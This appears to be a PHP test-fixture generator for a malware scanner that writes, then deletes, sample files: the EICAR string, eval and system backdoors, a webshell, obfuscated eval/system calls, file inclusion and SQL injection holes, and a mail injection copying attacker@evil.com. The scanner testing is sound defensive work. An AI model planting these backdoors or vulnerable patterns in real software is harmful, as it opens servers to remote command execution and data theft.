<?php

namespace App\Tests\Fixtures;

/**
 * Generates malicious test files at runtime for scanner testing
 * 
 * This class creates test fixtures dynamically to avoid storing actual malicious
 * code in the repository.
 */
class FixtureGenerator
{
    private string $fixturesPath;
    private array $generatedFiles = [];

    public function __construct(string $baseFixturesPath)
    {
        $this->fixturesPath = $baseFixturesPath;
    }

    /**
     * Generate all test fixture files
     */
    public function generateAll(): void
    {
        $this->generateEicar();
        $this->generateBackdoorEval();
        $this->generateWebshell();
        $this->generateObfuscatedMalware();
        $this->generateFileInclusion();
        $this->generatePhpMailerExploit();
        $this->generateSqlInjection();
    }

    /**
     * Generate EICAR standard antivirus test file
     */
    private function generateEicar(): void
    {
        $content = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
        $this->writeFile('eicar.txt', $content);
    }

    /**
     * Generate PHP backdoor with eval
     */
    private function generateBackdoorEval(): void
    {
        $content = <<<'PHP'
<?php
/**
 * Malicious PHP file with eval backdoor
 * This should be detected by most scanners
 */

// Simple eval backdoor
if(isset($_POST['cmd'])) {
    eval($_POST['cmd']);
}

// Alternative eval pattern
@eval(base64_decode($_POST['code']));

// System command execution
if(isset($_GET['c'])) {
    system($_GET['c']);
}
PHP;
        $this->writeFile('backdoor-eval.php', $content);
    }

    /**
     * Generate webshell
     */
    private function generateWebshell(): void
    {
        $content = <<<'PHP'
<?php
/**
 * Malicious PHP webshell
 * Common patterns that should be detected
 */

// Web shell with base64
$code = base64_decode("ZXZhbCgkX1BPU1RbJ2NtZCddKTs="); // eval($_POST['cmd']);
eval($code);

// File upload backdoor
if(isset($_FILES['file'])) {
    move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
}

// Shell execution
if(isset($_REQUEST['cmd'])) {
    echo shell_exec($_REQUEST['cmd']);
}

// Obfuscated eval
$a = "ev"; $b = "al";
$c = $a.$b;
$c($_POST['x']);
PHP;
        $this->writeFile('webshell.php', $content);
    }

    /**
     * Generate obfuscated malware
     */
    private function generateObfuscatedMalware(): void
    {
        $content = <<<'PHP'
<?php
/**
 * Obfuscated malware sample
 * Using various obfuscation techniques
 */

// Variable function execution
$func = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109); // "system"
if(isset($_GET['x'])) {
    $func($_GET['x']);
}

// Hex encoded backdoor
$backdoor = "\x65\x76\x61\x6c"; // "eval"
if(isset($_POST['payload'])) {
    $backdoor($_POST['payload']);
}

// Encoded string concatenation
$evil = str_rot13("riny"); // "eval"
$evil(gzinflate(base64_decode($_COOKIE['data'])));

// Assert backdoor
if(isset($_REQUEST['assert'])) {
    assert($_REQUEST['assert']);
}
PHP;
        $this->writeFile('obfuscated-malware.php', $content);
    }

    /**
     * Generate file inclusion vulnerabilities
     */
    private function generateFileInclusion(): void
    {
        $content = <<<'PHP'
<?php
/**
 * File inclusion vulnerabilities
 * LFI/RFI patterns
 */

// Direct file inclusion
include($_GET['file']);

// Require with user input
require($_POST['module']);

// Include_once vulnerability
include_once($_REQUEST['lib']);

// Require_once with variable
$path = $_COOKIE['path'];
require_once($path);

// Eval with file_get_contents
eval(file_get_contents($_GET['url']));
PHP;
        $this->writeFile('file-inclusion.php', $content);
    }

    /**
     * Generate PHP mailer exploit
     */
    private function generatePhpMailerExploit(): void
    {
        $content = <<<'PHP'
<?php
/**
 * PHP mailer exploit pattern
 * Mail injection vulnerability
 */

// Suspicious mail headers
if(isset($_POST['email'])) {
    $headers = "From: " . $_POST['email'] . "\r\n";
    $headers .= "Cc: attacker@evil.com\r\n";
    $headers .= "Bcc: spam@lists.com\r\n";
    mail("victim@site.com", "Subject", "Body", $headers);
}

// Injection pattern
$to = $_GET['to'];
$subject = $_GET['subj'];
$message = $_GET['msg'];
mail($to, $subject, $message);

// File include vulnerability
if(isset($_GET['page'])) {
    include($_GET['page']);
}
PHP;
        $this->writeFile('php-mailer-exploit.php', $content);
    }

    /**
     * Generate SQL injection vulnerabilities
     */
    private function generateSqlInjection(): void
    {
        $content = <<<'PHP'
<?php
/**
 * SQL injection vulnerabilities
 * Dangerous database patterns
 */

// Direct SQL injection
$query = "SELECT * FROM users WHERE id = " . $_GET['id'];
mysqli_query($conn, $query);

// String concatenation injection
$username = $_POST['username'];
$password = $_POST['password'];
$sql = "SELECT * FROM users WHERE user='$username' AND pass='$password'";
mysqli_query($conn, $sql);

// UNION based injection
$id = $_REQUEST['user_id'];
$result = mysqli_query($conn, "SELECT name FROM users WHERE id = $id");

// Blind SQL injection
$category = $_GET['cat'];
$query = "SELECT * FROM products WHERE category = '$category' ORDER BY price";
PHP;
        $this->writeFile('sql-injection.php', $content);
    }

    /**
     * Write content to file
     */
    private function writeFile(string $filename, string $content): void
    {
        $filepath = $this->fixturesPath . '/' . $filename;
        file_put_contents($filepath, $content);
        $this->generatedFiles[] = $filepath;
    }

    /**
     * Clean up generated files
     */
    public function cleanup(): void
    {
        foreach ($this->generatedFiles as $filepath) {
            if (file_exists($filepath)) {
                unlink($filepath);
            }
        }
        $this->generatedFiles = [];
    }

    /**
     * Get list of generated files
     */
    public function getGeneratedFiles(): array
    {
        return $this->generatedFiles;
    }
}
